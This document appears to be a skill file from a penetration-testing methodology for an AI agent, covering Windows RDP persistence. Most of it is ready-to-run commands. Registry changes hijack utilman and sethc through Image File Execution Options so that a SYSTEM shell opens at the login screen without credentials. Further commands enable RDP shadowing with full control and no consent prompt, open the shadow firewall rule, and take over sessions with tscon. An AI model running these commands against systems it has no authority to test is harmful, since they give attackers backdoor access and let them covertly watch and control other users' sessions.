# Windows Persistence — RDP

Pre-authentication RDP persistence (utilman/sethc IFEO debugger replacement) and RDP Shadowing. Each planted change is a `state-change` gate (`rules/core.md` §2).

## RDP Persistence

### Accessibility Binary Replacement (utilman / sethc)

Image File Execution Options can redirect accessibility tools to
`cmd.exe` — at the RDP login screen, pressing Windows+U (utilman) or
hitting Shift five times (sethc) spawns a SYSTEM command prompt
without any credentials:

```powershell
# utilman — press Windows Key+U at the login screen
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /t REG_SZ /v Debugger /d "C:\windows\system32\cmd.exe" /f

# sethc — hit Shift 5 times at the login screen
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /t REG_SZ /v Debugger /d "C:\windows\system32\cmd.exe" /f
```

### RDP Shadowing

RDP Shadowing allows viewing or controlling another user's active RDP
session. Requires `TermService` running and SYSTEM or the target
account's password.

Enable shadow mode by setting the `Shadow` registry value — value `2`
(`EnableInputNoNotify`) gives full interactive control without
prompting the target user:

```powershell
reg.exe add "\\MYSERVER\HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services" /V Shadow /T REG_DWORD /D 2 /F
```

Enable the firewall rule if network issues arise:

```powershell
$so = New-CimSessionOption -Protocol Dcom
$s = New-CimSession -ComputerName MYSERVER -SessionOption $so
$fwrule = Get-CimInstance -Namespace ROOT\StandardCimv2 -ClassName MSFT_NetFirewallRule -Filter 'DisplayName="Remote Desktop - Shadow (TCP-In)"' -CimSession $s
$fwrule | Invoke-CimMethod -MethodName Enable
```

Enumerate active sessions and shadow one:

```powershell
quser.exe /SERVER:MYSERVER

# Shadow session 1 with full control, no consent prompt
mstsc /v:MYSERVER /shadow:1 /noConsentPrompt /control
```

On older systems, use `tscon.exe` instead:

```powershell
psexec -s cmd
cmd /k tscon 2 /dest:console
```

## Next steps

Re-established foothold → `skill_ref('internal-methodology', 'pivot-ligolo-chisel')`;
harvested credentials → `skill_load('internal-methodology')` § Actions Worth Flagging. Linux host-level
persistence → `skill_ref('linux-host-methodology', 'linux-persistence')`. AD-domain
persistence → `ad-methodology` (`skill_ref('ad-methodology', 'persistence')`).
